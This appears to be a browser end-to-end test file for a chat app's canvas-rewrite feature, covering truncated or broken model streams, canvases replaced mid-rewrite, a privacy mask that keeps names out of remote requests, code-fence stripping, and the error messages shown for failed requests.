const pull = (id, to) => S(([id, to]) => {
  const sl = window.__sl, i = sl.app.chats.findIndex(x => x.id === id), x = JSON.parse(JSON.stringify(sl.app.chats[i]));
  if (to.canvas) x.canvas = { ...to.canvas, versions: to.canvas.versions.map(v => ({ ...v, at: Date.now() })) };
  if (to.title) x.canvas.title = to.title;
  sl.app.chats[i] = x; sl.renderAll();
}, [id, to]);
const BUDGET = { title: 'budget.py', kind: 'code', lang: 'python', file: 'budget.py', open: true, vi: 0, versions: [{ text: 'total = 1', note: 'Start' }] };
const asking = () => S(() => window.__sl.app.asking);

test('a rewrite that ran into the context window, or that the service ended for want of room, leaves the canvas as it was', async () => {
  const id = await chat('say: The chat whose rewrite runs out of room.');
  await trees(id); await editMode();
  // Claude: the context window of the model reached cuts the answer off as the length limit does.
  await answered(A.said('Trees are', 'model_context_window_exceeded'), async () => { await change('Make it shorter'); await ended(); });
  assert.equal(await heldLine(), CUT);
  assert.equal(await heldText(), 'Trees are');
  assert.deepEqual((await canvasOf(id)).texts, TREES);
  await heldButton('Discard').click();
  // DeepSeek: out of room on its side, it ended the answer before it was done.
  const was = await S(() => [window.__sl.S.provider, window.__sl.S.model]);
  await ui.use('deepseek', 'deepseek-flash');
  try {
    await answered([C.d({ role: 'assistant', content: '' }), C.d({ content: 'Trees are ' }), C.d({ content: 'tall' }), C.d({}, 'insufficient_system_resource'), C.usage(10, 5), C.DONE],
      async () => { await change('Say it again'); await ended(); });
    assert.equal(await heldLine(), REFUSED);
    assert.equal(await heldText(), 'Trees are tall');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
    await heldButton('Discard').click();
  } finally { await ui.use(...was); }
});

test('a model on this device whose stream stops halfway leaves the canvas as it was; with its closing frame the rewrite lands', async () => {
  const id = await chat('say: The chat whose local model stops.');
  await trees(id); await editMode();
  const was = await S(() => [window.__sl.S.provider, window.__sl.S.model]);
  await ui.use('local', 'local-test-model');
  try {
    // No finish reason, which a model on this device may leave out, and no [DONE] either: it broke off.
    await answered([C.d({ role: 'assistant', content: '' }), C.d({ content: 'Trees are ' })], async () => { await change('Make it shorter'); await ended(); });
    assert.equal(await heldLine(), BROKE);
    assert.equal(await heldText(), 'Trees are ');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
    await heldButton('Discard').click();
    // The same without a finish reason, but with the closing frame: whole.
    await answered([C.d({ role: 'assistant', content: '' }), C.d({ content: 'Trees are tall.' }), C.DONE], async () => { await change('Say it in three words'); await ended(); });
    assert.deepEqual(await canvasOf(id), { vi: 3, texts: [...TREES, 'Trees are tall.'], notes: [...NOTES, 'Say it in three words'] });
    assert.equal(await helds(), 0);
  } finally { await ui.use(...was); }
});

test('a rewrite that broke off before any text came says so, not that the service could not be reached', async () => {
  const id = await chat('say: The chat whose rewrite breaks at once.');
  await trees(id); await editMode(); await noToast();
  // The service answered and the stream ended before any text.
  await answered([A.start()], async () => { await change('Make it shorter'); await ended(); });
  assert.equal(await toastText(), BROKE + ' Your request is back in the box below the canvas.');
  assert.equal(await helds(), 0);
  assert.deepEqual((await canvasOf(id)).texts, TREES);
});

test('a rewrite of a canvas that was replaced meanwhile stops without landing, and what it held goes', async () => {
  const id = await chat('say: The chat whose canvas is replaced.');
  await trees(id); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    // Another device replaced the canvas while it streams: the rewrite of the old text stops, and nothing lands.
    await noToast();
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').length > 0, 'the start of the answer');
    await page.focus('#cvText');
    await pull(id, { canvas: BUDGET });
    await until(async () => !(await lives()) && await asking() === 0, 'the rewrite to stop', 5000);
    await sleep(300);
    assert.deepEqual(await canvasOf(id), { vi: 0, texts: ['total = 1'], notes: ['Start'] });
    assert.equal(await helds(), 0);
    assert.deepEqual(await goName(), ['Apply change', 'Apply change']);
    assert.equal(await toastText(), '');
    assert.equal(await page.evaluate(() => document.activeElement && document.activeElement.id), 'cvText', 'the focus stays in the text');
    // What a stopped rewrite held goes when another device replaces the canvas.
    await trees(id); await editMode();
    await change('Say it shorter');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
    await pull(id, { canvas: BUDGET });
    assert.equal(await helds(), 0);
    assert.deepEqual((await canvasOf(id)).texts, ['total = 1']);
  } finally { app.model.script(null); }
  // Also when it is replaced here, by the Canvas button of a block in the reply (a canvas of one version goes without a question).
  const here = await chat('say: A script.\n\n```python\nprint(1)\n```');
  await S(id => { const sl = window.__sl, c = sl.app.chats.find(x => x.id === id); c.canvas = { title: 'Notes', kind: 'doc', lang: '', file: '', open: true, vi: 0, versions: [{ text: 'Trees grow slowly.', at: Date.now(), note: 'Start' }] }; sl.saveChats(); sl.renderAll(); }, here);
  await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    await change('Say it longer');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
  } finally { app.model.script(null); }
  await page.locator('#thread button[title="Open in the canvas to edit with Sleutel"]').last().click();
  await until(async () => (await canvasOf(here)).texts[0] === 'print(1)', 'the canvas replaced');
  assert.equal(await helds(), 0);
  assert.deepEqual((await canvasOf(here)).texts, ['print(1)']);
});

test('under the privacy mask a title that came anew while a rewrite was on its way is read before it goes', async () => {
  const was = await S(() => { const S = window.__sl.S; return JSON.stringify({ mask: S.mask, localUrl: S.localUrl, provider: S.provider, model: S.model }); });
  await S(() => { const S = window.__sl.S; S.mask = { ...S.mask, on: true, detect: true }; window.__sl.saveSettings(); });
  await ui.use('local', 'local-test-model'); await ui.use('anthropic', 'claude-sonnet-5');
  const NAMES = ['Sofie Janssens', 'Jan Peeters'];
  const kind = r => /^List the personal names/.test(sysOf(r.body)) ? 'names' : asks(r) ? 'change' : 'other';
  let answer = { text: LONG, pace: 60 };
  app.model.script(r => kind(r) === 'names' ? { text: JSON.stringify(NAMES.filter(n => JSON.stringify(r.body).includes(n))) } : kind(r) === 'change' ? answer : null);
  const leaked = () => app.model.requests.filter(r => r.provider !== 'local' && NAMES.some(n => JSON.stringify(r.body).includes(n))).map(kind);
  try {
    const id = await chat('say: Hi.');
    await S(id => { const sl = window.__sl, c = sl.app.chats.find(x => x.id === id); c.canvas = { open: true, title: 'Plain notes', kind: 'doc', lang: '', file: '', vi: 0, versions: [{ text: 'Trees grow slowly.', at: Date.now(), note: 'Start' }] }; sl.saveChats(); sl.renderAll(); }, id);
    await editMode();
    // Stopped and held; another device names a person in the title; Keep what came; then a message with the canvas open.
    await change('Make it longer');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
    await pull(id, { title: 'Letter to Sofie Janssens' });
    await heldButton('Keep what came').click();
    app.model.requests.length = 0;
    await ui.say('say: Thanks.'); await ui.reply(/Thanks\./);
    assert.deepEqual(leaked(), [], 'the title that came meanwhile was read for names before it went');
    // A whole rewrite while another device renames the canvas.
    answer = { text: 'Trees grow slowly and well.', pace: 300 };
    await change('Make it warmer');
    await until(async () => ((await liveText()) || '').length > 0, 'the start of the answer');
    await pull(id, { title: 'Notes for Jan Peeters' });
    await ended();
    assert.equal((await canvasOf(id)).texts.at(-1), 'Trees grow slowly and well.');
    app.model.requests.length = 0;
    await ui.say('say: Thanks again.'); await ui.reply(/Thanks again\./);
    assert.deepEqual(leaked(), [], 'the title renamed during the rewrite was read for names before it went');
  } finally {
    app.model.script(null);
    await S(was => { const S = window.__sl.S, w = JSON.parse(was); S.mask = w.mask; S.localUrl = w.localUrl; S.provider = w.provider; S.model = w.model; window.__sl.saveSettings(); }, was);
  }
});

test('what came of a rewrite that did not end whole holds no half marker of the request, and a document keeps its own fence', async () => {
  const id = await chat('say: The chat whose rewrites are cut in a marker.');
  const set = (kind, text) => S(([id, kind, text]) => { const sl = window.__sl, c = sl.app.chats.find(x => x.id === id); c.canvas = { open: true, title: 'x', kind, lang: kind === 'code' ? 'js' : '', file: '', vi: 0, versions: [{ text, at: Date.now(), note: 'Start' }] }; sl.saveChats(); sl.renderAll(); }, [id, kind, text]);
  const cutIn = (...pieces) => [A.start(), A.open(0, { type: 'text', text: '' }), ...pieces.map(p => A.delta(0, A.text(p))), { type: 'content_block_stop', index: 0 }, A.end('max_tokens', 5)];
  const held = async (kind, text, pieces) => {
    await set(kind, text); await editMode(); await noToast();
    await answered(cutIn(...pieces), async () => { await change('Rewrite it'); await ended(); });
    const got = await heldText();
    if (await helds()) await heldButton('Discard').click();
    return got;
  };
  // Code: only the fence that opens the answer came; the fence that closes it came in half.
  assert.equal(await held('code', 'const a = 0;', ['```js']), null);
  assert.equal(await toastText(), CUT + ' Your request is back in the box below the canvas.', 'nothing to keep');
  assert.equal(await held('code', 'const a = 0;', ['```js\n', 'const a = 1;\n', '``']), 'const a = 1;');
  // A document: half of the >>> that the request put around the text.
  assert.equal(await held('doc', 'Trees grow slowly.', ['<<<\n', 'Trees grow.\n', '>>']), 'Trees grow.');
  // A fence around a document names no language or that of a document; a fence that names another is the document's own.
  assert.equal(await held('doc', 'Trees grow slowly.', ['```markdown\n', '# Trees\nThey gro']), '# Trees\nThey gro');
  assert.equal(await held('doc', 'Trees grow slowly.', ['```bash\n', 'npm i\nnpm run b']), '```bash\nnpm i\nnpm run b');
  // A document that starts with a fence of its own keeps it.
  assert.equal(await held('doc', '```\nnpm i\n```\n\nThen run it.', ['```\n', 'npm i\nnpm t']), '```\nnpm i\nnpm t');
  // ... also when the answer is wrapped in a fence of a document all the same: the wrapper comes off, its own block stays.
  assert.equal(await held('doc', '```bash\nnpm i\n```\n\nThen run it.', ['```markdown\n', '```bash\nnpm ci\n```\n\nThen ru']), '```bash\nnpm ci\n```\n\nThen ru');
  // Whole answers: a fence around code comes off as before; the document's own block stays.
  await set('code', 'const a = 0;'); await editMode();
  await answered(A.said('```js\nconst a = 2;\n```'), async () => { await change('Make it two'); await ended(); });
  assert.equal((await canvasOf(id)).texts.at(-1), 'const a = 2;');
  await set('doc', 'Trees grow slowly.'); await editMode();
  await answered(A.said('```bash\nnpm i\n```'), async () => { await change('Make it a command'); await ended(); });
  assert.equal((await canvasOf(id)).texts.at(-1), '```bash\nnpm i\n```');
  // A document that starts with a block of its own, answered whole inside a fence of a document: the wrapper comes off.
  // Answered bare, or as one block like its own, it keeps its fences.
  await set('doc', '```bash\nnpm i\n```\n\nThen run it.'); await editMode();
  await answered(A.said('```markdown\n```bash\nnpm ci\n```\n\nThen run it.\n```'), async () => { await change('Use npm ci'); await ended(); });
  assert.equal((await canvasOf(id)).texts.at(-1), '```bash\nnpm ci\n```\n\nThen run it.');
  await set('doc', '```bash\nnpm i\n```'); await editMode();
  await answered(A.said('```bash\nnpm ci\n```'), async () => { await change('Use npm ci'); await ended(); });
  assert.equal((await canvasOf(id)).texts.at(-1), '```bash\nnpm ci\n```');
});

// A change that ended with nothing put in the canvas and nothing held (IMPROVE2 errors-6): the request goes back into
// the change request box when that box is still empty, and the toast says so, without the Retry of a reply. The focus goes
// there when it was in the canvas or nowhere. A request typed meanwhile stays as it was typed, and the toast leaves out
// that the request is back. A change that lands, and one whose text is held, are as before: the box stays empty.
test('a change that failed before any text came puts the request back in its box', async () => {
  const id = await chat('say: The chat whose change fails.');
  await trees(id); await editMode(); await noToast();
  const ASK = '#canvas [aria-label="Change request"]', BACK = ' Your request is back in the box below the canvas.';
  const asked = () => page.inputValue(ASK), active = () => page.evaluate(() => document.activeElement && (document.activeElement.id || document.activeElement.getAttribute('aria-label')));
  // A change held until go() lets it go on, answered with what answer gives (as ever when it gives nothing).
  const heldUntil = answer => { let go = () => {}; const gate = new Promise(r => { go = r; });
    const handler = async route => { if (!isChange(bodyOf(route))) return route.fallback(); await gate; const a = answer(); return a ? route.fulfill(a) : route.fallback().catch(() => {}); };
    return { handler, go: () => go() }; };
  const FIVE = () => ({ status: 500, contentType: 'application/json', body: JSON.stringify({ type: 'error', error: { type: 'api_error', message: 'Internal server error' } }) });
  // The service answers 500.
  app.model.script(r => asks(r) ? { error: { status: 500, message: 'Internal server error' } } : null);
  try {
    await change('Add a line about the roots');
    await ended();
    await until(async () => !!(await toastText()), 'the toast');
    assert.equal(await toastText(), "Anthropic's API had a problem." + BACK);
    assert.equal(await asked(), 'Add a line about the roots');
    assert.equal(await focused(), 'Change request');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
    assert.equal(await helds(), 0);
  } finally { app.model.script(null); }
  // Offline.
  await noToast();
  await ui.ctx.setOffline(true);
  try {
    await change('Add a line about the leaves');
    await ended();
    await until(async () => !!(await toastText()), 'the toast');
    assert.equal(await toastText(), 'This device is offline.' + BACK);
    assert.equal(await asked(), 'Add a line about the leaves');
  } finally { await ui.ctx.setOffline(false); }
  // Stopped before any text came.
  let h = heldUntil(() => null);
  await page.route(MODEL, h.handler);
  try {
    await noToast();
    await change('Say it in three words');
    await page.waitForSelector('#canvas .cv-live');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await ended();
    assert.equal(await toastText(), 'The change was stopped. The canvas is as it was.' + BACK);
    assert.equal(await asked(), 'Say it in three words');
    assert.equal(await focused(), 'Change request');
  } finally { h.go(); await page.unroute(MODEL, h.handler); }
  // A request typed while the change was on its way stays; the toast does not say the request is back.
  h = heldUntil(FIVE);
  await page.route(MODEL, h.handler);
  try {
    await noToast();
    await change('Make it about oaks');
    await page.waitForSelector('#canvas .cv-live');
    await page.fill(ASK, 'Make it about birches');
    h.go(); await ended();
    await until(async () => !!(await toastText()), 'the toast');
    assert.equal(await toastText(), "Anthropic's API had a problem.");
    assert.equal(await asked(), 'Make it about birches');
  } finally { h.go(); await page.unroute(MODEL, h.handler); }
  // The focus elsewhere (the message box): the request goes back, the focus stays where it is.
  await page.fill(ASK, '');
  h = heldUntil(FIVE);
  await page.route(MODEL, h.handler);
  try {
    await noToast();
    await change('Make it about willows');
    await page.waitForSelector('#canvas .cv-live');
    await page.focus('#input');
    h.go(); await ended();
    await until(async () => !!(await toastText()), 'the toast');
    assert.equal(await toastText(), "Anthropic's API had a problem." + BACK);
    assert.equal(await asked(), 'Make it about willows');
    assert.equal(await active(), 'input', 'the focus stayed in the message box');
  } finally { h.go(); await page.unroute(MODEL, h.handler); }
  // A change that lands, and one whose text is held: the box stays empty, as before.
  await page.fill(ASK, '');
  await noToast();
  await answered(A.said('Trees grow fast.'), async () => { await change('Make it fast'); await ended(); });
  assert.match(await toastText(), /^Canvas updated: /);
  assert.equal(await asked(), '');
  await answered(A.said('Trees are', 'max_tokens'), async () => { await change('Make it shorter'); await until(async () => await helds() === 1, 'the cut-off rewrite, held'); });
  assert.equal(await asked(), '');
  await heldButton('Discard').click();
});

// Signed out of this site while a change was asked on the site's road to Claude (review of IMPROVE2 part 3): a reload
// would close the canvas and lose the request that is back in its box, so the toast says how to sign in again without
// one, and to send the request again; nothing of the canvas changed.
test('a change asked while signed out of this site says to sign in from another tab, with the request back in its box', async () => {
  const id = await chat('say: The chat whose change meets the sign-in.');
  await trees(id); await editMode(); await noToast();
  const ASK = '#canvas [aria-label="Change request"]';
  const out = async route => { if (!isChange(bodyOf(route))) return route.fallback();
    return route.fulfill({ status: 401, contentType: 'application/json', body: JSON.stringify({ error: 'Not signed in through Cloudflare Access', detail: 'no header' }) }); };
  await page.route(MODEL, out);
  try {
    await change('Add a line about the bark');
    await ended();
    await until(async () => !!(await toastText()), 'the toast');
    assert.equal(await toastText(), 'You are signed out of this site. Open this site in another tab to sign in again, then send your request again. Your request is back in the box below the canvas.');
    assert.equal(await page.inputValue(ASK), 'Add a line about the bark');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
  } finally { await page.unroute(MODEL, out); }
});

// IMPROVE5 step 3, the fix round of note (13) (errors-3 of the review of 1b71d6a, as the person checker found it): a change
// of the canvas that the service refuses with a 400 before any text came says which service refused it, in its words,
// with the request back in its box, and never tells the person to change a message or remove an attachment: a canvas
// request has no attachment, and it is back in its box to be changed. Seen failing before the cure: 'Anthropic refused
// this message (error 400): max_tokens: … Change the message or remove an attachment. Your request is back in the box
// below the canvas.' (the probe own-canvas of the person checker saw the same).
test('a change the service refuses with a 400 says who refused it, in its words, with the request back in its box and nothing about a message', async () => {
  const id = await chat('say: The chat whose change is refused.');
  await trees(id); await editMode(); await noToast();
  const MAX = 'max_tokens: 64000 > 32000, which is the maximum allowed number of output tokens for this model';
  app.model.script(r => asks(r) ? { error: { status: 400, type: 'invalid_request_error', message: MAX } } : null);
  try {
    await change('Add a line about the bark');
    await ended();
    await until(async () => !!(await toastText()), 'the toast');
    const said = await toastText();
    assert.equal(said, `Anthropic refused it (error 400): ${MAX}. Your request is back in the box below the canvas.`);
    assert.doesNotMatch(said, /message|attachment/);
    assert.equal(await page.inputValue('#canvas [aria-label="Change request"]'), 'Add a line about the bark');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
  } finally { app.model.script(null); }
});

test('the page logged no errors', () => {
  assert.deepEqual(ui.errors.filter(e => !/Failed to load resource/.test(e)), []);
});
